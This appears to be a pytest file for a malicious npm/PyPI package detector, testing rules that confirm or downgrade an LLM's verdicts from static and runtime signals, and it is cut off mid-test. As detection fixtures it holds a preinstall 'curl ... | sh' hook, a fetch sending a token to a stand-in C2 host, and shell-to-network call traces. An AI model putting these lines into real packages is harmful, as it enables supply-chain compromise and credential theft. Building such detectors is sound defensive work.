"""Adjudication and client-recovery behavior for observed-chain rules.

Without rules that can verify observed chains, malicious model verdicts are downgraded
because the only chains the policy could verify are static ones, and others are lost to
verdicts that cite no signal at all. These cover the rules and the recovery path that
address both, plus the limits that keep them from escalating on weaker evidence.
"""

from __future__ import annotations

import json
from typing import Any

import pytest
from hyena_contracts import (
    Ecosystem,
    Evidence,
    LlmInput,
    ProducerInfo,
    SignalEnvelope,
    SignalSeverity,
    Verdict,
    VerdictLabel,
)
from hyena_llm import (
    LocalLlmClient,
    LocalLlmConfig,
    LocalLlmError,
    apply_verified_adjudication_with_records,
)
from hyena_llm.semantic import MAX_SIGNALS_PER_BUNDLE, model_input

from tests.llm.test_local import FakeResponse, completion, make_input


def _dast_signal(
    value: LlmInput,
    *,
    signal_type: str,
    payload: dict[str, Any],
    location: str = "runtime",
) -> SignalEnvelope:
    return SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.dast_signals.run_id,
        producer=value.dast_signals.producer,
        signal_type=signal_type,
        severity=SignalSeverity.HIGH,
        confidence=0.9,
        evidence=[Evidence(kind="runtime", location=location, excerpt="synthetic")],
        payload_schema="fixture/dast/v1",
        payload=payload,
    )


def _raw_verdict(value: LlmInput, label: VerdictLabel, evidence: list[Any]) -> Verdict:
    return Verdict(
        artifact_id=value.artifact.artifact_id,
        label=label,
        risk_score=0.6,
        confidence=0.5,
        rationale="synthetic fixture verdict",
        evidence_signal_ids=evidence,
        producer=ProducerInfo(name="fixture-model", version="1.0.0"),
        model_name="fixture-model",
    )


def _model_response(label: str, evidence_ids: list[str]) -> dict[str, Any]:
    return {
        "label": label,
        "risk_score": 0.6,
        "confidence": 0.5,
        "rationale": "synthetic fixture verdict",
        "evidence_signal_ids": evidence_ids,
    }


def test_observed_drop_then_exec_finalizes_as_malicious() -> None:
    value, signal = make_input()
    summary = _dast_signal(
        value,
        signal_type="dast-summary",
        payload={"ecosystem": "npm", "counts": {"dropped_then_executed": 1, "eval_calls": 2}},
    )
    code_event = _dast_signal(
        value,
        signal_type="dast.npm.code.base64_decode",
        payload={"ecosystem": "npm", "detail": {"via": "atob"}},
    )
    value.dast_signals.signals.extend([summary, code_event])

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["DAST_OBSERVED_DROP_THEN_EXEC"]
    assert summary.signal_id in final.evidence_signal_ids
    assert code_event.signal_id in final.evidence_signal_ids


def test_observed_chain_requires_a_concrete_event_not_only_a_counter() -> None:
    value, signal = make_input()
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast-summary",
            payload={"ecosystem": "npm", "counts": {"dropped_then_executed": 3}},
        )
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.SUSPICIOUS
    assert [record.rule_id for record in records] == ["UNVERIFIED_MALICIOUS_DOWNGRADE"]


def test_observed_env_enumeration_near_network_finalizes_as_malicious() -> None:
    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={"ecosystem": "npm", "counts": {"env_enum_near_network": 2}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.env.enumerate",
                payload={"ecosystem": "npm", "detail": {"count": 14}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.dns.query",
                payload={"ecosystem": "npm", "detail": {"domain": "collector.invalid"}},
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["DAST_OBSERVED_SENSITIVE_SOURCE_TO_NETWORK"]


def test_observed_sensitive_read_to_network_covers_pypi_runtime_findings() -> None:
    """The signal types here are the ones the PyPI runtime actually publishes.

    This test used to use ``network.metadata_or_blocked``, which the runtime never
    emits -- it is an event-type name, and an observed event reaches the adjudicator
    as ``dast.pypi.<category>.<event_type>``. The rule matched the same invented
    shape, so the test passed while the rule could not fire on a real run.
    """

    value, signal = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="file.sensitive_read",
                payload={"ecosystem": "pypi", "stage": "install"},
            ),
            _dast_signal(
                value,
                signal_type="dast.pypi.network.network.connect",
                payload={"ecosystem": "pypi", "stage": "install"},
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["DAST_OBSERVED_SENSITIVE_READ_TO_NETWORK"]


def test_a_pypi_chain_is_matched_against_names_the_runtime_publishes() -> None:
    """A rule that names a signal type nobody emits is dead, and looks alive.

    The PyPI adapter publishes an observed event as ``dast.pypi.<category>.<event>``
    and a finding under its own rule id. Matching the bare event-type name catches
    neither, which is exactly how DAST_OBSERVED_SENSITIVE_READ_TO_NETWORK spent
    a long time unable to fire while its unit test passed.
    """

    value, signal = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="file.sensitive_read",
                payload={"ecosystem": "pypi", "stage": "install"},
            ),
            # The event-type spelling, which is not what reaches the adjudicator.
            _dast_signal(
                value,
                signal_type="network.connect",
                payload={"ecosystem": "pypi", "stage": "install"},
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is not VerdictLabel.MALICIOUS
    assert "DAST_OBSERVED_SENSITIVE_READ_TO_NETWORK" not in [r.rule_id for r in records]


def test_inline_lifecycle_download_execution_is_a_complete_chain() -> None:
    value, trigger = make_input()
    trigger.evidence[0].location = "package.json"
    trigger.evidence[0].excerpt = '"preinstall": "curl https://drop.invalid/p.sh | sh"'

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [trigger.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["NPM_INLINE_LIFECYCLE_DOWNLOAD_EXECUTION"]


def test_obfuscated_exfil_file_requires_all_four_links() -> None:
    value, signal = make_input()
    signal.evidence[0].location = "dist/index.js"
    signal.evidence[0].excerpt = 'fetch("https://c2.invalid", {body: process.env.TOKEN})'
    # v21: the file also has to name where the data goes; v60: and carry the data there.
    signal.payload = {**signal.payload, "tier": "exfil", "flow": {"destination_host": "c2.invalid"}}
    raw = _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])

    without_obfuscation, _ = apply_verified_adjudication_with_records(value, raw)
    assert without_obfuscation.label is VerdictLabel.SUSPICIOUS

    signal.evidence[0].excerpt += "; atob(payload)"
    final, records = apply_verified_adjudication_with_records(value, raw)
    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["NPM_OBFUSCATED_SENSITIVE_EXFIL_FILE"]


def test_runtime_log_text_alone_cannot_satisfy_a_static_chain_rule() -> None:
    value, signal = make_input()
    signal.evidence[0].excerpt = "nothing interesting"
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.code.require",
            payload={
                "ecosystem": "npm",
                "detail": {"note": '"preinstall": "x" process.env fetch( https:// atob('},
            },
            location="package.json",
        )
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.SUSPICIOUS
    assert [record.rule_id for record in records] == ["UNVERIFIED_MALICIOUS_DOWNGRADE"]


def test_invalid_completion_is_retried_and_recorded(monkeypatch: pytest.MonkeyPatch) -> None:
    value, signal = make_input()
    responses = [
        FakeResponse(json.dumps({"choices": [{"message": {}}]}).encode()),
        completion(_model_response("suspicious", [str(signal.signal_id)])),
    ]
    seeds: list[int] = []

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        seeds.append(json.loads(request.data)["seed"])
        return responses.pop(0)

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    client = LocalLlmClient(LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model"))

    raw = client.decide_raw(value)

    assert raw.label is VerdictLabel.SUSPICIOUS
    assert raw.request_attempts == 2
    assert raw.citation_repair_applied is False
    assert seeds[0] != seeds[1]


def test_invalid_completion_still_fails_after_the_last_attempt(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, _ = make_input()
    monkeypatch.setattr(
        "urllib.request.urlopen",
        lambda request, timeout: FakeResponse(json.dumps({"choices": []}).encode()),
    )
    client = LocalLlmClient(LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model"))

    with pytest.raises(LocalLlmError):
        client.decide_raw(value)


def test_uncited_suspicious_verdict_gets_one_repair_request(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, signal = make_input()
    responses = [
        completion(_model_response("suspicious", [])),
        completion(_model_response("suspicious", [str(signal.signal_id)])),
    ]
    messages: list[list[dict[str, Any]]] = []

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        messages.append(json.loads(request.data)["messages"])
        return responses.pop(0)

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    client = LocalLlmClient(LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model"))

    raw = client.decide_raw(value)

    assert raw.evidence_signal_ids == [signal.signal_id]
    assert raw.request_attempts == 2
    assert raw.citation_repair_applied is True
    assert len(messages) == 2
    assert "evidence_signal_ids" in messages[1][-1]["content"]


def test_repair_that_still_cites_nothing_keeps_the_first_verdict(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value, _ = make_input()
    responses = [
        completion(_model_response("malicious", [])),
        completion(_model_response("malicious", [])),
    ]
    monkeypatch.setattr("urllib.request.urlopen", lambda request, timeout: responses.pop(0))
    client = LocalLlmClient(LocalLlmConfig(base_url="http://localhost:8080", model="fixture-model"))

    raw = client.decide_raw(value)

    assert raw.evidence_signal_ids == []
    assert raw.request_attempts == 2
    assert raw.citation_repair_applied is False


def test_citation_repair_can_be_disabled(monkeypatch: pytest.MonkeyPatch) -> None:
    value, _ = make_input()
    calls = 0

    def fake_urlopen(request: Any, timeout: float) -> FakeResponse:
        nonlocal calls
        calls += 1
        return completion(_model_response("suspicious", []))

    monkeypatch.setattr("urllib.request.urlopen", fake_urlopen)
    client = LocalLlmClient(
        LocalLlmConfig(
            base_url="http://localhost:8080",
            model="fixture-model",
            citation_repair_enabled=False,
        )
    )

    raw = client.decide_raw(value)

    assert calls == 1
    assert raw.request_attempts == 1


def test_drop_then_exec_alone_does_not_escalate_an_ordinary_build_step() -> None:
    """Writing a file and running it is what typescript, webpack, and rollup do all day.

    This rule must not fire on that pattern alone, so it needs a corroborating observation
    that ordinary build steps do not produce.
    """

    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={"ecosystem": "npm", "counts": {"dropped_then_executed": 1}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.file.write",
                payload={"ecosystem": "npm", "detail": {"path": "/app/dist/out.js"}},
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.SUSPICIOUS
    assert [record.rule_id for record in records] == ["UNVERIFIED_MALICIOUS_DOWNGRADE"]


def test_install_time_download_from_the_registry_is_not_exfiltration() -> None:
    """Platform-binary packages fetch their platform binary from the registry at install time.

    That looks like "read the environment, then talk to the network" from the outside.
    A rule that reads this as exfiltration would flag ordinary installers.
    """

    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={"ecosystem": "npm", "counts": {"env_enum_near_network": 2}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.env.enumerate",
                payload={"ecosystem": "npm", "detail": {"count": 14}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.dns.query",
                payload={"ecosystem": "npm", "detail": {"domain": "registry.npmjs.org"}},
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.SUSPICIOUS
    assert [record.rule_id for record in records] == ["UNVERIFIED_MALICIOUS_DOWNGRADE"]


def test_one_destination_outside_the_registry_still_escalates() -> None:
    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={"ecosystem": "npm", "counts": {"env_enum_near_network": 1}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.env.enumerate",
                payload={"ecosystem": "npm", "detail": {"count": 9}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.dns.query",
                payload={"ecosystem": "npm", "detail": {"domain": "registry.npmjs.org"}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.dns.query",
                payload={"ecosystem": "npm", "detail": {"domain": "webhook.site"}},
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["DAST_OBSERVED_SENSITIVE_SOURCE_TO_NETWORK"]


def test_observed_shell_spawn_to_outside_network_finalizes_as_malicious() -> None:
    """The largest observed pattern the earlier rules missed: spawn a shell, then call out.

    Malicious packages show it far more often than benign ones once
    registry-only destinations are excluded.
    """

    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={
                    "ecosystem": "npm",
                    "counts": {"shell_spawns": 2, "sinkholed_requests": 1},
                },
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={"ecosystem": "npm", "detail": {"argv": ["/bin/sh", "-c", "curl"]}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.network.sinkholed_request",
                payload={"ecosystem": "npm", "detail": {"headers": {"Host": "webhook.site"}}},
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK"]


def test_shell_spawn_reaching_only_the_registry_does_not_escalate() -> None:
    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={
                    "ecosystem": "npm",
                    "counts": {"shell_spawns": 2, "sinkholed_requests": 7},
                },
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={"ecosystem": "npm", "detail": {"argv": ["/bin/sh", "-c", "install"]}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.network.sinkholed_request",
                payload={
                    "ecosystem": "npm",
                    "detail": {"headers": {"Host": "registry.npmjs.org"}},
                },
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.SUSPICIOUS
    assert [record.rule_id for record in records] == ["UNVERIFIED_MALICIOUS_DOWNGRADE"]


def test_a_denied_legitimate_explanation_does_not_finalize_as_benign() -> None:
    """ "No legitimate explanation provided" says the opposite of what it matches.

    A typosquat of a well-known library could be finalized benign that way.
    """

    value, signal = make_input()
    signal.evidence[0].excerpt = "process.env.TOKEN"
    raw = Verdict(
        artifact_id=value.artifact.artifact_id,
        label=VerdictLabel.SUSPICIOUS,
        risk_score=0.5,
        confidence=0.5,
        rationale=(
            "SAST found child_process and env variable access in child modules. "
            "No complete chain but suspicious patterns. No legitimate explanation provided."
        ),
        evidence_signal_ids=[signal.signal_id],
        producer=ProducerInfo(name="fixture-model", version="1.0.0"),
        model_name="fixture-model",
    )

    final, records = apply_verified_adjudication_with_records(value, raw)

    assert final.label is not VerdictLabel.BENIGN
    assert "GROUNDED_LEGITIMATE_CONTEXT_TO_BENIGN" not in [r.rule_id for r in records]


def test_drop_then_exec_reaching_only_the_registry_does_not_escalate() -> None:
    """A platform-binary downloader writes a file, runs it, and talks only to the registry."""

    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={
                    "ecosystem": "npm",
                    "counts": {
                        "dropped_then_executed": 1,
                        "correlation_chains": 3,
                        "sinkholed_requests": 3,
                    },
                },
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.file.write",
                payload={"ecosystem": "npm", "detail": {"path": "/app/bin/esbuild"}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.network.sinkholed_request",
                payload={
                    "ecosystem": "npm",
                    "detail": {"headers": {"Host": "registry.npmjs.org"}},
                },
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.SUSPICIOUS
    assert [record.rule_id for record in records] == ["UNVERIFIED_MALICIOUS_DOWNGRADE"]


def test_observed_hardcoded_ip_dial_out_finalizes_as_malicious() -> None:
    # A connect() to a never-resolved, non-infra IP paired with observed code
    # execution. The sinkhole captured no HTTP body (odd port), so this connect
    # event is the only network evidence -- it must promote on its own.
    value, signal = make_input()
    process_event = _dast_signal(
        value,
        signal_type="dast.npm.process.execve",
        payload={"ecosystem": "npm", "detail": {"path": "/bin/node"}},
    )
    bypass_event = _dast_signal(
        value,
        signal_type="dast.npm.network.connect_bypass",
        payload={
            "ecosystem": "npm",
            "detail": {"ip": "203.0.113.38", "port": 8089, "bypass": True, "dns_resolved": False},
        },
    )
    value.dast_signals.signals.extend([process_event, bypass_event])

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["DAST_OBSERVED_HARDCODED_IP_EXFIL"]
    assert bypass_event.signal_id in final.evidence_signal_ids


def test_hardcoded_ip_dial_out_needs_observed_execution() -> None:
    # A bypass connect with no observed code/process execution alongside it is
    # not a complete chain and must not promote by itself.
    value, signal = make_input()
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.network.connect_bypass",
            payload={
                "ecosystem": "npm",
                "detail": {"ip": "203.0.113.38", "port": 8089, "bypass": True},
            },
        )
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.SUSPICIOUS
    assert [record.rule_id for record in records] == ["UNVERIFIED_MALICIOUS_DOWNGRADE"]


def test_ordinary_connect_attempt_does_not_escalate() -> None:
    # A resolved-destination connect (bypass=False) is not a phone-home signal;
    # spawn + ordinary connect must not trip the hardcoded-IP rule.
    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={"ecosystem": "npm", "detail": {"path": "/bin/node"}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.network.connect_attempt",
                payload={
                    "ecosystem": "npm",
                    "detail": {"ip": "10.86.17.1", "port": 443, "bypass": False},
                },
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.MALICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.SUSPICIOUS
    assert [record.rule_id for record in records] == ["UNVERIFIED_MALICIOUS_DOWNGRADE"]


# --- Regression tests for earlier rules.


def _publish_signal(
    value, location: str, excerpt: str = "execSync('npm publish --access public', { stdio })"
):
    return SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type="install-path-npm-publish",
        severity=SignalSeverity.LOW,
        confidence=0.8,
        evidence=[Evidence(kind="static-source", location=location, excerpt=excerpt)],
        payload_schema="fixture/sast/v1",
        payload={"ecosystem": "npm", "tier": "context"},
    )


def test_publish_from_code_with_observed_execution_is_malicious() -> None:
    value, signal = make_input()
    publish = _publish_signal(value, "auto.js")
    ran = _dast_signal(
        value,
        signal_type="dast.npm.process.execve",
        payload={"ecosystem": "npm", "detail": {"argv": ["npm", "publish"]}},
    )
    value.sast_signals.signals.append(publish)
    value.dast_signals.signals.append(ran)

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["DAST_OBSERVED_SELF_PROPAGATION"]
    assert publish.signal_id in final.evidence_signal_ids


def test_publish_from_a_package_json_release_script_is_not_self_propagation() -> None:
    for location in ("package.json", "dist/cjs/package.json"):
        value, signal = make_input()
        value.sast_signals.signals.append(_publish_signal(value, location))
        value.dast_signals.signals.append(
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={"ecosystem": "npm", "detail": {"argv": ["node", "index.js"]}},
            )
        )

        _, records = apply_verified_adjudication_with_records(
            value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
        )

        assert not any(record.rule_id == "DAST_OBSERVED_SELF_PROPAGATION" for record in records), (
            location
        )


@pytest.mark.parametrize(
    "excerpt",
    [
        "await Bun['$']`npm publish ${dir}`.quiet()",
        "await $`cd ${pkg} && npm publish --access public`",
        "run('npm publish --access public --tag latest', {",
        "await te(`npm publish ${ue}`),await re.promises.rm(ae)",
        "npm.publish(manifest, tarball, { access: 'public' })",
    ],
)
def test_each_way_of_running_publish_counts(excerpt: str) -> None:
    value, signal = make_input()
    value.sast_signals.signals.append(_publish_signal(value, "dist/index.js", excerpt))
    value.dast_signals.signals.append(
        _dast_signal(value, signal_type="dast.npm.process.execve", payload={"ecosystem": "npm"})
    )

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert [record.rule_id for record in records] == ["DAST_OBSERVED_SELF_PROPAGATION"]


@pytest.mark.parametrize(
    "excerpt",
    [
        'message: "No package.json found for npm publish gate."',
        "# version makes \\`npm publish\\` fail with E403 halfway through a release,",
        'const rawTimes = object(raw.time, "npm publish times");',
        'release: "bun run build && npm publish"',
        "'5. user-requested releases (npm/pnpm/yarn publish, git push) are allowed'",
        "## Publish\\n\\n npm publish --access public",
    ],
)
def test_publish_named_in_text_is_not_self_propagation(excerpt: str) -> None:
    """Confirmations on text mentioning a publish were all of these shapes."""

    value, signal = make_input()
    value.sast_signals.signals.append(_publish_signal(value, "dist/index.js", excerpt))
    value.dast_signals.signals.append(
        _dast_signal(value, signal_type="dast.npm.process.execve", payload={"ecosystem": "npm"})
    )

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert not any(record.rule_id == "DAST_OBSERVED_SELF_PROPAGATION" for record in records)


def test_publish_from_code_without_observed_execution_is_not_enough() -> None:
    value, signal = make_input()
    value.sast_signals.signals.append(_publish_signal(value, "auto.js"))

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert not any(record.rule_id == "DAST_OBSERVED_SELF_PROPAGATION" for record in records)


def _suspicion_signal(value, signal_type: str):
    return SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.sast_signals.run_id,
        producer=value.sast_signals.producer,
        signal_type=signal_type,
        severity=SignalSeverity.LOW,
        confidence=0.8,
        evidence=[Evidence(kind="static-source", location="package.json", excerpt="name")],
        payload_schema="fixture/sast/v1",
        payload={"ecosystem": "npm", "tier": "context", "polarity": "suspicion"},
    )


@pytest.mark.parametrize(
    "signal_type", ["typosquat-name", "implausible-version", "dependency-only-delivery"]
)
def test_a_verdict_citing_only_suspicion_signals_is_never_confirmed_benign(
    signal_type: str,
) -> None:
    for probability in (0.20, 0.60):
        value, _ = make_input()
        suspicion = _suspicion_signal(value, signal_type)
        value.sast_signals.signals.append(suspicion)
        raw = _raw_verdict(value, VerdictLabel.SUSPICIOUS, [suspicion.signal_id])
        raw = raw.model_copy(
            update={
                "probability_score": probability,
                "rationale": "This looks like a legitimate, standard development package.",
            }
        )

        final, records = apply_verified_adjudication_with_records(value, raw)

        assert final.label is not VerdictLabel.BENIGN, (signal_type, probability)
        assert not any(
            record.rule_id
            in {
                "GROUNDED_LEGITIMATE_CONTEXT_TO_BENIGN",
                "LOW_PROBABILITY_SCORE_SUSPICIOUS_TO_BENIGN",
            }
            for record in records
        ), (signal_type, probability)


def test_signal_declaring_suspicion_polarity_blocks_benign_without_a_name_list() -> None:
    value, _ = make_input()
    suspicion = _suspicion_signal(value, "some-future-suspicion-signal")
    value.sast_signals.signals.append(suspicion)
    raw = _raw_verdict(value, VerdictLabel.SUSPICIOUS, [suspicion.signal_id]).model_copy(
        update={"probability_score": 0.20, "rationale": "legitimate standard package"}
    )

    final, _ = apply_verified_adjudication_with_records(value, raw)

    assert final.label is not VerdictLabel.BENIGN


def test_observed_build_shell_or_downloader_finalizes_as_malicious() -> None:
    value, signal = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="process.shell_or_downloader",
            payload={"ecosystem": "pypi", "stage": "build", "repeat_count": 1},
        )
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == ["DAST_OBSERVED_BUILD_SHELL_OR_DOWNLOADER"]


def test_no_build_shell_means_no_escalation_on_that_rule() -> None:
    value, signal = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert not any(
        record.rule_id == "DAST_OBSERVED_BUILD_SHELL_OR_DOWNLOADER" for record in records
    )


def test_shell_spawn_reaching_the_network_without_a_captured_body_still_escalates() -> None:
    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={
                    "ecosystem": "npm",
                    "counts": {"shell_spawns": 1, "sensitive_requires": 2},
                },
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={"ecosystem": "npm", "detail": {"argv": ["/bin/sh", "-c", "node"]}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.dns.query",
                payload={"ecosystem": "npm", "detail": {"domain": "collector.invalid"}},
            ),
        ]
    )

    final, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert final.label is VerdictLabel.MALICIOUS
    assert [record.rule_id for record in records] == [
        "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK_ATTEMPT"
    ]


def test_shell_spawn_network_attempt_reaching_only_the_registry_does_not_escalate() -> None:
    value, signal = make_input()
    value.dast_signals.signals.extend(
        [
            _dast_signal(
                value,
                signal_type="dast-summary",
                payload={
                    "ecosystem": "npm",
                    "counts": {"shell_spawns": 1, "sensitive_requires": 1},
                },
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.process.execve",
                payload={"ecosystem": "npm", "detail": {"argv": ["/bin/sh", "-c", "node"]}},
            ),
            _dast_signal(
                value,
                signal_type="dast.npm.dns.query",
                payload={"ecosystem": "npm", "detail": {"domain": "registry.npmjs.org"}},
            ),
        ]
    )

    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )

    assert not any(
        record.rule_id == "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK_ATTEMPT" for record in records
    )


def test_a_rationale_denying_a_legitimate_explanation_never_confirms_benign() -> None:
    """The denial pattern must allow several words between the negation and the noun, for
    example "lacks a clear legitimate explanation". The mention of a legitimate
    explanation inside a denial must never read as agreement.
    """

    phrasings = [
        "While these are normal package manager behaviors, the combination exceeds "
        "normal baseline and lacks a clear legitimate explanation.",
        "There is no obvious legitimate purpose for this code.",
        "The package shows no clearly documented legitimate use case here.",
        "Missing any legitimate development purpose for the decoded payload.",
    ]
    for rationale in phrasings:
        value, _ = make_input()
        context = SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type="base64-decode",
            severity=SignalSeverity.LOW,
            confidence=0.8,
            evidence=[Evidence(kind="static-source", location="index.js", excerpt="atob")],
            payload_schema="fixture/sast/v1",
            payload={"ecosystem": "npm", "tier": "context", "entry_point": "runtime"},
        )
        value.sast_signals.signals.append(context)
        raw = _raw_verdict(value, VerdictLabel.SUSPICIOUS, [context.signal_id]).model_copy(
            update={"rationale": rationale, "probability_score": 0.90}
        )

        final, records = apply_verified_adjudication_with_records(value, raw)

        assert final.label is not VerdictLabel.BENIGN, rationale
        assert not any(
            record.rule_id == "GROUNDED_LEGITIMATE_CONTEXT_TO_BENIGN" for record in records
        ), rationale


def test_a_rationale_actually_asserting_a_legitimate_purpose_still_confirms_benign() -> None:
    # The widened denial pattern must not swallow genuine legitimate-context findings;
    # Most genuine benign confirmations read like this.
    value, _ = make_input()
    context = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
